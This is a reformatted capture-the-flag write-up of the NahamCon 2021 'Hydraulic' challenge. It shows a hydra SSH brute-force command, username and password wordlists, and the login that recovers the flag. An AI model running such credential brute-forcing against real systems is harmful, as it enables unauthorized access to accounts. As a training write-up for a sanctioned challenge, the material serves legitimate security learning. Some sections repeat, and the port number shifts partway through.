# Hydraulic

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AF4FC8BE4444E2C3`
> Repository: xnomas/Nahamcon-2021-Writeups
> Original path: The-Mission/Hydraulic/README.md
> Source: https://github.com/xnomas/Nahamcon-2021-Writeups/blob/b043e15b29b0613b1f5748449a934c4a180fcdf8/The-Mission/Hydraulic/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

We are supposed to ssh in: ssh -p 30946 challenge.nahamcon.com. But as who and how? Well we have some lists from Lyra. And what rhymes with Hydraulic? Hydra! Wait... that's not how rhyming works...

## Concept

We are supposed to ssh in: ssh -p 30946 challenge.nahamcon.com. But as who and how? Well we have some lists from Lyra. And what rhymes with Hydraulic? Hydra! Wait... that's not how rhyming works...

## Objective

Reproduce the documented solution for Hydraulic and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Hydra
- Hydra (command 2)
- Hydra (command 3)
- Getting the flag:

## Tools

hydra

## Phases

### analysis: Hydra

Hydra is a credential bruteforcing tool that we will use as follows:

```bash
hydra -L users -P wordlist ssh://challenge.nahamcon.com:30946

-L users => L denotes a list of users; l would be a single username

-P wordlist => P denotes a list of passwords; p would be a single password

ssh:// => the service

challenge.nahamcon.com => the host

:30946 => the port
```

### analysis: Hydra (command 2)

Hydra is a credential bruteforcing tool that we will use as follows:

Documented artifact:
passwords:

starstar
allstars
starstruck
starshine
starsky
popstars
starship
bluestars
pinkstars
superstars
ilovestars
rockstars
thestars
starscream
gostars
shootingstars
northstars
alpinestars
starsign
moonandstars
starsrock
luckystars
iluvstars
fivestars
redstars
mystars
lovestars
dallasstars
moonstars
sunmoonstars
starsailor
silverstars
sevenstars
lilstars
dotaallstars
sunstars
starsun
starsstars
starsareblind
pokerstars
magicstars
divastars
blackstars
starstarstar
starsearch
luvstars
greenstars
deathstars
brightstars
twinstars
starsinthesky
starshooter
starsha
threestars
summerstars
starspirit
starshollow
starsandstripes
starsandmoons
nightstars
metrostars
icstars
hoodstars
deadstars
citystars

### analysis: Hydra (command 3)

Hydra is a credential bruteforcing tool that we will use as follows:

Documented artifact:
users: 

orion
pavo
gus
vela
hercules
leo
lyra
gemini

### flag_recovery: Getting the flag:

After just a little bit of time this appears:

```bash
ssh -p 32432 pavo@challenge.nahamcon.com

pavo@challenge.nahamcon.com's password: <REDACTED_SECRET>
```

**Expected:** [32432][ssh] host: challenge.nahamcon.com   login: pavo  password: <REDACTED_SECRET>

### flag_recovery: Getting the flag: (command 2)

After just a little bit of time this appears:

```bash
pavo@hydraulic-6cd1af33c856d4b5-6f5bb8b867-q9fgh:~$ ls
flag.txt
pavo@hydraulic-6cd1af33c856d4b5-6f5bb8b867-q9fgh:~$ cat flag.txt
<REDACTED_FLAG>
```

**Expected:** [32432][ssh] host: challenge.nahamcon.com   login: pavo  password: <REDACTED_SECRET>

## Source

- Repository: `xnomas/Nahamcon-2021-Writeups`
- Path: `The-Mission/Hydraulic/README.md`
- Commit: `b043e15b29b0613b1f5748449a934c4a180fcdf8`
- URL: https://github.com/xnomas/Nahamcon-2021-Writeups/blob/b043e15b29b0613b1f5748449a934c4a180fcdf8/The-Mission/Hydraulic/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
